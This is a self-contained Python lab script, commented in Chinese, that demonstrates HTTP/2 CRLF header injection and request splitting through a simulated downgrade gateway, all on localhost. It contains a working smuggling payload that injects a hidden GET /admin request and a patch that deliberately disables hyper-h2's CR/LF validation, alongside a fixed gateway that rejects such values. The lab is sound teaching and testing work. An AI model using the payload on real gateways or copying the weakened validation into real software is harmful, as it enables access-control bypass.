#!/usr/bin/env python3
# H2.CRLF 降级注入靶场：HTTP/2 头值（field value）里夹带裸 CR/LF。
# RFC 9113 字段校验禁止头值含 CR/LF，但部分 h2 栈收包侧不校验；网关降级到
# HTTP/1.1 后端时若把该头值原样拼进请求行，后端会把一个头值拆成两个头、
# 甚至拆出一条完整的新请求（request splitting）。
# 用法：python projects/web/lab08-tecl/h2crlf_lab.py
# 全部只监听 127.0.0.1 临时端口，不联网。
#
# 与 h2cl_lab.py / h2te_lab.py 同一骨架：hyper-h2 只做帧编解码，模拟
# 「h2 终止 + H1.1 降级」网关。hyper-h2 4.4.1 的收包侧 validate_headers
# 会经 _reject_illegal_characters 拒绝头值里的 CR/LF；本靶场只放开
# 「头值里的 CR/LF」这一个口子（见 _install_crlf_patch），头名校验、
# NUL 校验、首尾空白校验全部保留。
import os
import socket
import sys
import threading

import h2.config
import h2.connection
import h2.events
import h2.utilities
from h2.exceptions import ProtocolError

FLAG = b"FLAG{h2crlf_smuggled}"
# 头值里注入的字节：先结束当前头行，再塞一条完整的 /admin 请求。
# 前端只发了一个 GET /；后端会解析出两条请求。
INJECT = "user\r\n\r\nGET /admin HTTP/1.1\r\nX-Internal: 1"
# H2CRLF_DUMP=1 时把网关真正发往后端的 H1.1 字节打到 stderr，便于核对报文
DUMP = os.environ.get("H2CRLF_DUMP") == "1"


def _install_crlf_patch():
    """只放开头值里的 CR/LF，其余 RFC 9113 头校验保持原样。

    hyper-h2 4.4.1 的校验链（h2/utilities.py）：
      validate_headers → _validate_host_authority_header → _reject_pseudo_header_fields
        → _reject_connection_header → _reject_te → _reject_empty_header_names
        → _reject_illegal_characters          # 这里拒绝头值中的 CR/LF/NUL
    发包侧 validate_outbound_headers 不调用 _reject_illegal_characters，
    所以攻击客户端不用打补丁，只有网关的收包侧需要放开。
    """
    orig = h2.utilities._reject_illegal_characters
    HeaderTuple = h2.utilities.HeaderTuple

    def _allow_crlf_in_value(headers, flags):
        for name, value in headers:
            # 头名规则原样保留：小写 ASCII，不含 0x00-0x20 / 0x7f+
            for c in name:
                if c <= 0x20 or 0x41 <= c <= 0x5a or c >= 0x7f:
                    raise ProtocolError(
                        f"Invalid character in header name: {name!r}."
                    )
            # 值里只禁 NUL；CR/LF 放行（这正是本靶场模拟的缺陷栈行为）
            if 0x00 in value:
                raise ProtocolError(f"Invalid NUL in header value: {value!r}.")
            if value[:1] in (b" ", b"\t") or value[-1:] in (b" ", b"\t"):
                raise ProtocolError(
                    f"Invalid leading/trailing whitespace in value: {value!r}."
                )
            yield HeaderTuple(name, value)

    h2.utilities._reject_illegal_characters = _allow_crlf_in_value
    return orig


def parse_head(buf):
    end = buf.find(b"\r\n\r\n")
    if end < 0:
        return None
    head = buf[:end].decode("latin1")
    lines = head.split("\r\n")
    parts = lines[0].split(" ")
    method = parts[0] if parts else ""
    path = parts[1] if len(parts) > 1 else ""
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return end, method, path, headers


def h1_response(path, headers):
    if path == "/admin" and headers.get("x-internal") == "1":
        return b"200 OK", FLAG
    if path == "/":
        return b"200 OK", b"OK"
    return b"404 Not Found", b"not found"


def backend_conn(conn):
    """按 H1.1 解析的后端；同连接支持流水线，走私出来的第二条请求就靠这一点。"""
    buf = b""
    try:
        while True:
            data = conn.recv(65536)
            if not data:
                break
            buf += data
            while True:
                h = parse_head(buf)
                if h is None:
                    break
                hdr_end, method, path, headers = h
                if not method or not path or not path.startswith("/"):
                    conn.close()
                    return
                cl = int(headers.get("content-length", "0") or "0")
                body_end = hdr_end + 4 + cl
                if len(buf) < body_end:
                    break
                status, body = h1_response(path, headers)
                conn.sendall(
                    b"HTTP/1.1 " + status + b"\r\nContent-Length: "
                    + str(len(body)).encode() + b"\r\n\r\n" + body
                )
                buf = buf[body_end:]
                if not buf:
                    break
    except (OSError, ValueError):
        pass
    finally:
        try:
            conn.close()
        except OSError:
            pass


class Backend:
    def __init__(self):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=backend_conn, args=(conn,), daemon=True).start()

    def close(self):
        self.sock.close()


class H2Front:
    """H2 → H1.1 降级网关。

    vulnerable=True：客户端普通头（含带 CR/LF 的头值）原样写进上游请求。
    vulnerable=False：任一普通头值含 CR 或 LF，直接回 400，不转发。
    """

    def __init__(self, backend_port, vulnerable):
        self.backend_port = backend_port
        self.vulnerable = vulnerable
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        while True:
            try:
                conn, _ = self.sock.accept()
            except OSError:
                return
            threading.Thread(target=self._stream, args=(conn,), daemon=True).start()

    def _stream(self, conn):
        cfg = h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        h2c = h2.connection.H2Connection(config=cfg)
        h2c.initiate_connection()
        conn.sendall(h2c.data_to_send())
        streams = {}
        try:
            while True:
                data = conn.recv(65536)
                if not data:
                    return
                try:
                    events = h2c.receive_data(data)
                except Exception:
                    return
                for ev in events:
                    if isinstance(ev, h2.events.RequestReceived):
                        streams[ev.stream_id] = {"headers": ev.headers, "body": b""}
                    elif isinstance(ev, h2.events.DataReceived):
                        streams[ev.stream_id]["body"] += ev.data
                        h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                    elif isinstance(ev, h2.events.StreamEnded):
                        st = streams.pop(ev.stream_id, None)
                        if st is not None:
                            self._forward(h2c, ev.stream_id, st)
                out = h2c.data_to_send()
                if out:
                    conn.sendall(out)
        except OSError:
            return
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _forward(self, h2c, stream_id, st):
        headers = dict(st["headers"])
        body = st["body"]
        method = headers.get(":method", "GET")
        path = headers.get(":path", "/")
        authority = headers.get(":authority", "victim")

        # 回显/拒收都是 400 时不需要转发
        plain = [(n, v) for n, v in st["headers"] if not n.startswith(":")]

        if not self.vulnerable:
            bad = [(n, v) for n, v in plain if "\r" in v or "\n" in v]
            if bad:
                detail = f"bad header value for {bad[0][0]}".encode("utf-8")
                h2c.send_headers(
                    stream_id,
                    [(":status", "400"), ("content-type", "text/plain")],
                )
                h2c.send_data(stream_id, detail, end_stream=True)
                return

        lines = [f"{method} {path} HTTP/1.1", f"Host: {authority}"]
        for name, value in plain:
            lines.append(f"{name}: {value}")
        head = ("\r\n".join(lines) + "\r\n\r\n").encode("latin1")
        if DUMP:
            print(f"[upstream vulnerable={self.vulnerable}] {head + body!r}",
                  file=sys.stderr)

        acc = b""
        up = None
        try:
            up = socket.create_connection(("127.0.0.1", self.backend_port), timeout=1)
            up.sendall(head + body)
            up.settimeout(0.2)
            while True:
                chunk = up.recv(65536)
                if not chunk:
                    break
                acc += chunk
        except (OSError, socket.timeout):
            pass
        finally:
            if up is not None:
                try:
                    up.close()
                except OSError:
                    pass

        h2c.send_headers(stream_id, [(":status", "200"), ("content-type", "text/plain")])
        h2c.send_data(stream_id, acc, end_stream=True)

    def close(self):
        self.sock.close()


def h2_exchange(port, headers, body, timeout=2.0):
    cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    h2c = h2.connection.H2Connection(config=cfg)
    sock = socket.create_connection(("127.0.0.1", port), timeout=timeout)
    sock.settimeout(timeout)
    h2c.initiate_connection()
    sock.sendall(h2c.data_to_send())
    sid = h2c.get_next_available_stream_id()
    if body:
        h2c.send_headers(sid, headers, end_stream=False)
        h2c.send_data(sid, body, end_stream=True)
    else:
        h2c.send_headers(sid, headers, end_stream=True)
    sock.sendall(h2c.data_to_send())
    status, out = None, b""
    try:
        while True:
            data = sock.recv(65536)
            if not data:
                break
            for ev in h2c.receive_data(data):
                if isinstance(ev, h2.events.ResponseReceived):
                    status = dict(ev.headers).get(":status")
                elif isinstance(ev, h2.events.DataReceived):
                    out += ev.data
                    h2c.acknowledge_received_data(ev.flow_controlled_length, ev.stream_id)
                elif isinstance(ev, h2.events.StreamEnded):
                    return status, out
    except (OSError, socket.timeout):
        pass
    finally:
        try:
            sock.close()
        except OSError:
            pass
    return status, out


def h1_exchange(port, payload):
    s = socket.create_connection(("127.0.0.1", port), timeout=1)
    s.settimeout(0.5)
    s.sendall(payload)
    out = b""
    try:
        while True:
            chunk = s.recv(65536)
            if not chunk:
                break
            out += chunk
    except (OSError, socket.timeout):
        pass
    finally:
        s.close()
    return out


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    mode = "all"
    if "--fixed" in argv:
        mode = "fixed"
    elif "--vulnerable" in argv:
        mode = "vulnerable"

    _install_crlf_patch()
    backend = Backend()
    bp = backend.port
    fronts = []
    failed = 0

    def check(name, ok, detail=""):
        nonlocal failed
        print(f"{'PASS' if ok else 'FAIL'} {name}" + (f" :: {detail}" if detail else ""))
        if not ok:
            failed += 1

    try:
        control = h1_exchange(bp, b"GET /admin HTTP/1.1\r\nHost: victim\r\n\r\n")
        check("v6-control: 直连后端 GET /admin 无内部头被拒",
              b"404" in control and FLAG not in control,
              control.split(b"\r\n")[0].decode("latin1"))

        headers = [
            (":method", "GET"),
            (":path", "/"),
            (":scheme", "http"),
            (":authority", "victim"),
            ("x-role", INJECT),
        ]
        if mode in ("all", "vulnerable"):
            vuln = H2Front(bp, vulnerable=True)
            fronts.append(vuln)
            status, data = h2_exchange(vuln.port, headers, b"")
            check("v6-exploit: 头值里的裸 CRLF 降级后拆出 /admin 请求命中",
                  FLAG in data, f"status={status} body={data[:80]!r}")

        if mode in ("all", "fixed"):
            safe = H2Front(bp, vulnerable=False)
            fronts.append(safe)
            status, data = h2_exchange(safe.port, headers, b"")
            check("v6-fixed: 头值含 CR/LF 直接 400，不转发",
                  status == "400" and FLAG not in data, f"status={status}")
    finally:
        for front in fronts:
            front.close()
        backend.close()

    assertions = 3 if mode == "all" else 2
    suffix = "" if mode == "all" else f"，{mode} 模式"
    if failed == 0:
        print(f"WEB_H2CRLF: PASS ({assertions} 断言，全绿{suffix})")
    else:
        print(f"WEB_H2CRLF: FAIL ({failed} 条失败)")
    return 0 if failed == 0 else 1


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")
    sys.exit(main())
